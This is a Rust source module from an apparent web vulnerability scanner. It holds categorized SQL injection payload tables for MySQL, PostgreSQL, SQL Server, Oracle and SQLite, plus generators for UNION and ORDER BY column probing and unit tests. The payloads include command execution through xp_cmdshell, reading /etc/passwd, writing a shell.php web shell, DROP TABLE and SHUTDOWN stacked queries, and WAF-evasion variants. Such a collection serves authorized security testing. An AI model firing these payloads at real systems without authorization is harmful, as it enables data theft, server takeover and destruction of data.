//! SQL Injection payloads for different database types and attack vectors.
//!
//! This module provides categorized SQLi payloads for:
//! - Error-based SQLi
//! - Boolean-based blind SQLi
//! - Time-based blind SQLi
//! - Command execution
//! - File read/write
//! - Database-specific payloads

use crate::core::scanner::checks::vulnerabilities::sqli::{DatabaseType, SqliPayload};

/// Error-based SQLi payloads (trigger SQL errors)
pub const ERROR_BASED_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "'",
        description: "Single quote",
        error_keywords: &["sql", "mysql", "syntax", "error", "query", "warning"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "\"",
        description: "Double quote",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "`",
        description: "Backtick",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' OR '1'='1",
        description: "OR tautology",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1' OR 1=1 --",
        description: "Comment bypass",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' OR 'x'='x",
        description: "OR x=x tautology",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1' UNION SELECT NULL--",
        description: "UNION SELECT NULL",
        error_keywords: &["sql", "mysql", "syntax", "error", "query", "union"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' UNION SELECT 1,2,3--",
        description: "UNION SELECT with columns",
        error_keywords: &["sql", "mysql", "syntax", "error", "query", "union"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' UNION SELECT NULL,NULL--",
        description: "UNION SELECT multiple NULLs",
        error_keywords: &["sql", "mysql", "syntax", "error", "query", "union"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' UNION SELECT version()--",
        description: "UNION SELECT version",
        error_keywords: &["sql", "mysql", "postgres", "version", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' UNION SELECT table_name FROM information_schema.tables--",
        description: "UNION SELECT table info",
        error_keywords: &["sql", "mysql", "information_schema", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' AND GTID_SUBSET(@@version,1)--",
        description: "MySQL GTID error",
        error_keywords: &["gtid", "version", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT @@version), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) y)--",
        description: "MySQL error-based version disclosure",
        error_keywords: &["version", "error", "duplicate"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true, database_type: DatabaseType::MySql,
    },
];

/// Boolean-based blind SQLi payloads
pub const BOOLEAN_BASED_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "' AND 1=1--",
        description: "True condition",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' AND 1=2--",
        description: "False condition",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
        description: "MySQL version check",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
];

/// Time-based blind SQLi payloads
pub const TIME_BASED_PAYLOADS: &[SqliPayload] = &[
    // MySQL
    SqliPayload {
        payload: "' OR SLEEP(5)--",
        description: "MySQL SLEEP",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "' OR SLEEP(5)#",
        description: "MySQL SLEEP with hash",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "' OR (SELECT SLEEP(5))--",
        description: "MySQL SELECT SLEEP",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    // SQL Server
    SqliPayload {
        payload: "'; WAITFOR DELAY '0:0:5'--",
        description: "MSSQL WAITFOR",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "'; WAITFOR DELAY '0:0:5'#",
        description: "MSSQL WAITFOR with hash",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    // PostgreSQL
    SqliPayload {
        payload: "' OR pg_sleep(5)--",
        description: "PostgreSQL pg_sleep",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "' OR pg_sleep(5)#",
        description: "PostgreSQL pg_sleep with hash",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
];

/// Command execution payloads
pub const COMMAND_EXECUTION_PAYLOADS: &[SqliPayload] = &[
    // SQL Server
    SqliPayload {
        payload: "'; EXEC xp_cmdshell('whoami')--",
        description: "MSSQL Command Execution",
        error_keywords: &["xp_cmdshell", "command", "exec"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "'; EXEC master..xp_dirtree('C:\\')--",
        description: "MSSQL File Read",
        error_keywords: &["xp_dirtree", "file", "directory"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    // MySQL
    SqliPayload {
        payload: "' UNION SELECT LOAD_FILE('/etc/passwd')--",
        description: "MySQL File Read",
        error_keywords: &["load_file", "etc/passwd"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "' UNION SELECT 1 INTO OUTFILE '/var/www/html/shell.php'--",
        description: "MySQL Write File",
        error_keywords: &["outfile", "into", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
];

/// Stacked query payloads
pub const STACKED_QUERY_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "'; DROP TABLE users--",
        description: "Stacked DROP TABLE",
        error_keywords: &["drop", "table", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "'; SHUTDOWN--",
        description: "Stacked SHUTDOWN",
        error_keywords: &["shutdown", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
];

/// Bypass payloads
pub const BYPASS_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "'/**/OR/**/'1'='1",
        description: "Comment bypass with spaces",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "'%00 OR '1'='1",
        description: "Null byte bypass",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "'\x00 OR '1'='1",
        description: "Hex null byte bypass",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
];

/// PostgreSQL-specific payloads
pub const POSTGRESQL_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "1' UNION SELECT NULL,NULL,NULL--",
        description: "PostgreSQL UNION with 3 columns",
        error_keywords: &["sql", "postgresql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' UNION SELECT NULL,NULL,NULL,NULL--",
        description: "PostgreSQL UNION with 4 columns",
        error_keywords: &["sql", "postgresql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' UNION SELECT version(),NULL,NULL--",
        description: "PostgreSQL version disclosure",
        error_keywords: &["postgresql", "version"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' UNION SELECT current_database(),NULL,NULL--",
        description: "PostgreSQL current database",
        error_keywords: &["database"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' UNION SELECT current_user,NULL,NULL--",
        description: "PostgreSQL current user",
        error_keywords: &["user"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' UNION SELECT tablename,NULL FROM pg_tables WHERE schemaname='public'--",
        description: "PostgreSQL table enumeration",
        error_keywords: &["pg_tables", "table"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1' AND (SELECT CASE WHEN (1=1) THEN PG_SLEEP(3) ELSE PG_SLEEP(0) END)--",
        description: "PostgreSQL time-based conditional",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: false,
        database_type: DatabaseType::PostgreSql,
    },
    SqliPayload {
        payload: "1';SELECT PG_SLEEP(5)--",
        description: "PostgreSQL stacked PG_SLEEP",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: false,
        database_type: DatabaseType::PostgreSql,
    },
];

/// SQL Server-specific payloads
pub const SQLSERVER_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "1' UNION SELECT NULL,NULL,NULL--",
        description: "SQL Server UNION with 3 columns",
        error_keywords: &["sql", "mssql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1' UNION SELECT @@version,NULL,NULL--",
        description: "SQL Server version disclosure",
        error_keywords: &["version"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1' UNION SELECT name,NULL FROM master..sysdatabases--",
        description: "SQL Server database enumeration",
        error_keywords: &["sysdatabases", "database"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1' UNION SELECT table_name,NULL FROM information_schema.tables--",
        description: "SQL Server table enumeration",
        error_keywords: &["information_schema", "table"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1'; WAITFOR DELAY '0:0:5'--",
        description: "SQL Server WAITFOR 5s",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: false,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1'; IF (1=1) WAITFOR DELAY '0:0:5'--",
        description: "SQL Server conditional WAITFOR",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: false,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "1'; EXEC xp_cmdshell('whoami')--",
        description: "SQL Server command execution",
        error_keywords: &["xp_cmdshell"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
];

/// Oracle-specific payloads
pub const ORACLE_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "1' UNION SELECT NULL FROM DUAL--",
        description: "Oracle UNION with DUAL",
        error_keywords: &["oracle", "dual", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Oracle,
    },
    SqliPayload {
        payload: "1' UNION SELECT banner,NULL FROM v$version--",
        description: "Oracle version disclosure",
        error_keywords: &["banner", "version"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Oracle,
    },
    SqliPayload {
        payload: "1' UNION SELECT table_name,NULL FROM all_tables WHERE rownum=1--",
        description: "Oracle table enumeration",
        error_keywords: &["all_tables", "table"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Oracle,
    },
    SqliPayload {
        payload: "1' UNION SELECT username,NULL FROM all_users WHERE rownum=1--",
        description: "Oracle user enumeration",
        error_keywords: &["all_users", "user"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Oracle,
    },
    SqliPayload {
        payload: "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
        description: "Oracle time-based DBMS_PIPE",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: false,
        database_type: DatabaseType::Oracle,
    },
    SqliPayload {
        payload: "1' AND 1=CTXSYS.DRITHSX.SN(1,1)--",
        description: "Oracle error-based CTXSYS",
        error_keywords: &["ctxsys", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Oracle,
    },
];

/// SQLite-specific payloads
pub const SQLITE_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "1' UNION SELECT NULL,NULL,NULL--",
        description: "SQLite UNION with 3 columns",
        error_keywords: &["sqlite", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Sqlite,
    },
    SqliPayload {
        payload: "1' UNION SELECT sqlite_version(),NULL,NULL--",
        description: "SQLite version disclosure",
        error_keywords: &["sqlite_version"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Sqlite,
    },
    SqliPayload {
        payload: "1' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--",
        description: "SQLite table enumeration",
        error_keywords: &["sqlite_master", "table"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Sqlite,
    },
    SqliPayload {
        payload: "1' UNION SELECT sql,NULL FROM sqlite_master WHERE type='table'--",
        description: "SQLite schema extraction",
        error_keywords: &["sqlite_master", "create"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Sqlite,
    },
    SqliPayload {
        payload: "1' AND SUBSTR(sqlite_version(),1,1)='3'--",
        description: "SQLite boolean version check",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: false,
        database_type: DatabaseType::Sqlite,
    },
];

/// WAF bypass payloads
pub const WAF_BYPASS_PAYLOADS: &[SqliPayload] = &[
    SqliPayload {
        payload: "1' UnIoN SeLeCt 1,2,3--",
        description: "Case variation bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'UN/**/ION SEL/**/ECT 1,2,3--",
        description: "Inline comment bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'%20UNION%20SELECT%201,2,3--",
        description: "URL encoded bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'%2520UNION%2520SELECT%25201,2,3--",
        description: "Double URL encoded bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'\nUNION\nSELECT\n1,2,3--",
        description: "Newline injection bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'\tUNION\tSELECT\t1,2,3--",
        description: "Tab injection bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'/**/UNION/**/SELECT/**/1,2,3--",
        description: "Block comment bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1'/*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
        description: "MySQL version comment bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "1' AND '1'='1' /*!UNION*/ /*!SELECT*/ 1,2,3--",
        description: "MySQL inline union bypass",
        error_keywords: &["sql", "syntax", "error"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
];

/// All SQLi payloads combined
pub const ALL_PAYLOADS: &[SqliPayload] = &[
    // Error-based
    SqliPayload {
        payload: "'",
        description: "Single quote",
        error_keywords: &["sql", "mysql", "syntax", "error", "query", "warning"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "\"",
        description: "Double quote",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "`",
        description: "Backtick",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' OR '1'='1",
        description: "OR tautology",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1' OR 1=1 --",
        description: "Comment bypass",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "1' UNION SELECT NULL--",
        description: "UNION SELECT",
        error_keywords: &["sql", "mysql", "syntax", "error", "query"],
        is_time_based: false,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    // Time-based
    SqliPayload {
        payload: "' OR SLEEP(5)--",
        description: "MySQL SLEEP",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::MySql,
    },
    SqliPayload {
        payload: "'; WAITFOR DELAY '0:0:5'--",
        description: "MSSQL WAITFOR",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::SqlServer,
    },
    SqliPayload {
        payload: "' OR pg_sleep(5)--",
        description: "PostgreSQL pg_sleep",
        error_keywords: &[],
        is_time_based: true,
        is_boolean_based: false,
        is_error_based: true,
        database_type: DatabaseType::PostgreSql,
    },
    // Boolean-based
    SqliPayload {
        payload: "' AND 1=1--",
        description: "True condition",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
    SqliPayload {
        payload: "' AND 1=2--",
        description: "False condition",
        error_keywords: &[],
        is_time_based: false,
        is_boolean_based: true,
        is_error_based: true,
        database_type: DatabaseType::Generic,
    },
];

/// Generate UNION column enumeration payloads.
/// Returns payloads like "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--", etc.
pub fn generate_union_payloads(max_columns: usize) -> Vec<String> {
    (1..=max_columns)
        .map(|n| {
            let nulls = vec!["NULL"; n].join(",");
            format!("' UNION SELECT {}--", nulls)
        })
        .collect()
}

/// Generate ORDER BY payloads to determine column count.
/// Returns payloads like "' ORDER BY 1--", "' ORDER BY 2--", etc.
pub fn generate_order_by_payloads(max_columns: usize) -> Vec<String> {
    (1..=max_columns)
        .map(|n| format!("' ORDER BY {}--", n))
        .collect()
}

/// Generate UNION SELECT payloads with specific values for column type detection.
pub fn generate_union_type_payloads(num_columns: usize) -> Vec<String> {
    let mut payloads = Vec::new();

    // String test
    let string_nulls = vec!["'a'"; num_columns].join(",");
    payloads.push(format!("' UNION SELECT {}--", string_nulls));

    // Number test
    let num_nulls: Vec<String> = (1..=num_columns).map(|i| i.to_string()).collect();
    payloads.push(format!("' UNION SELECT {}--", num_nulls.join(",")));

    // Mixed test
    let mut mixed = Vec::new();
    for i in 0..num_columns {
        if i % 2 == 0 {
            mixed.push("NULL");
        } else {
            mixed.push("'a'");
        }
    }
    payloads.push(format!("' UNION SELECT {}--", mixed.join(",")));

    payloads
}

/// Get SQLi payloads by type
pub fn get_payloads_by_type(
    is_time_based: bool,
    is_boolean_based: bool,
    database_type: Option<DatabaseType>,
) -> Vec<&'static SqliPayload> {
    ALL_PAYLOADS
        .iter()
        .filter(|p| {
            (p.is_time_based == is_time_based || !is_time_based)
                && (p.is_boolean_based == is_boolean_based || !is_boolean_based)
                && (database_type.is_none() || p.database_type == database_type.unwrap())
        })
        .collect()
}

/// Get all SQLi payloads
pub fn get_all_payloads() -> Vec<SqliPayload> {
    ALL_PAYLOADS.to_vec()
}

/// Get payloads for a specific database
pub fn get_payloads_for_database(database: DatabaseType) -> Vec<&'static SqliPayload> {
    ALL_PAYLOADS
        .iter()
        .filter(|p| p.database_type == database || p.database_type == DatabaseType::Generic)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn error_based_payloads_not_empty() {
        assert!(!ERROR_BASED_PAYLOADS.is_empty());
    }

    #[test]
    fn boolean_based_payloads_not_empty() {
        assert!(!BOOLEAN_BASED_PAYLOADS.is_empty());
    }

    #[test]
    fn time_based_payloads_not_empty() {
        assert!(!TIME_BASED_PAYLOADS.is_empty());
    }

    #[test]
    fn command_execution_payloads_not_empty() {
        assert!(!COMMAND_EXECUTION_PAYLOADS.is_empty());
    }

    #[test]
    fn all_payloads_not_empty() {
        assert!(!ALL_PAYLOADS.is_empty());
        assert!(ALL_PAYLOADS.len() > 10);
    }

    #[test]
    fn get_payloads_by_type_time_based() {
        let payloads = get_payloads_by_type(true, false, None);
        assert!(!payloads.is_empty());
        assert!(payloads.iter().all(|p| p.is_time_based));
    }

    #[test]
    fn get_payloads_by_type_boolean_based() {
        let payloads = get_payloads_by_type(false, true, None);
        assert!(!payloads.is_empty());
        assert!(payloads.iter().all(|p| p.is_boolean_based));
    }

    #[test]
    fn get_payloads_for_database_mysql() {
        let payloads = get_payloads_for_database(DatabaseType::MySql);
        assert!(!payloads.is_empty());
    }

    #[test]
    fn get_payloads_for_database_postgres() {
        let payloads = get_payloads_for_database(DatabaseType::PostgreSql);
        assert!(!payloads.is_empty());
    }

    #[test]
    fn test_get_all_payloads() {
        let payloads = get_all_payloads();
        assert!(!payloads.is_empty());
        assert!(payloads.len() > 5);
    }

    #[test]
    fn generate_union_payloads_creates_correct_count() {
        let payloads = generate_union_payloads(5);
        assert_eq!(payloads.len(), 5);
        assert!(payloads[0].contains("' UNION SELECT NULL--"));
        assert!(payloads[4].contains("NULL,NULL,NULL,NULL,NULL"));
    }

    #[test]
    fn generate_order_by_payloads_creates_sequential() {
        let payloads = generate_order_by_payloads(3);
        assert_eq!(payloads.len(), 3);
        assert!(payloads[0].contains("ORDER BY 1"));
        assert!(payloads[1].contains("ORDER BY 2"));
        assert!(payloads[2].contains("ORDER BY 3"));
    }

    #[test]
    fn generate_union_type_payloads_creates_variants() {
        let payloads = generate_union_type_payloads(3);
        assert_eq!(payloads.len(), 3);
        // String test
        assert!(payloads[0].contains("'a','a','a'"));
        // Number test
        assert!(payloads[1].contains("1,2,3"));
    }

    #[test]
    fn postgresql_payloads_not_empty() {
        assert!(!POSTGRESQL_PAYLOADS.is_empty());
        assert!(POSTGRESQL_PAYLOADS.len() >= 5);
    }

    #[test]
    fn sqlserver_payloads_not_empty() {
        assert!(!SQLSERVER_PAYLOADS.is_empty());
        assert!(SQLSERVER_PAYLOADS.len() >= 5);
    }

    #[test]
    fn oracle_payloads_not_empty() {
        assert!(!ORACLE_PAYLOADS.is_empty());
        assert!(ORACLE_PAYLOADS.len() >= 5);
    }

    #[test]
    fn sqlite_payloads_not_empty() {
        assert!(!SQLITE_PAYLOADS.is_empty());
        assert!(SQLITE_PAYLOADS.len() >= 5);
    }

    #[test]
    fn waf_bypass_payloads_not_empty() {
        assert!(!WAF_BYPASS_PAYLOADS.is_empty());
        assert!(WAF_BYPASS_PAYLOADS.len() >= 5);
    }

    #[test]
    fn waf_bypass_payloads_include_case_variations() {
        assert!(WAF_BYPASS_PAYLOADS
            .iter()
            .any(|p| p.description.contains("Case")));
    }

    #[test]
    fn waf_bypass_payloads_include_comment_bypass() {
        assert!(WAF_BYPASS_PAYLOADS
            .iter()
            .any(|p| p.description.contains("comment")));
    }

    #[test]
    fn postgresql_payloads_are_postgresql_type() {
        assert!(POSTGRESQL_PAYLOADS
            .iter()
            .all(|p| p.database_type == DatabaseType::PostgreSql));
    }

    #[test]
    fn sqlserver_payloads_are_sqlserver_type() {
        assert!(SQLSERVER_PAYLOADS
            .iter()
            .all(|p| p.database_type == DatabaseType::SqlServer));
    }

    #[test]
    fn oracle_payloads_are_oracle_type() {
        assert!(ORACLE_PAYLOADS
            .iter()
            .all(|p| p.database_type == DatabaseType::Oracle));
    }

    #[test]
    fn sqlite_payloads_are_sqlite_type() {
        assert!(SQLITE_PAYLOADS
            .iter()
            .all(|p| p.database_type == DatabaseType::Sqlite));
    }
}
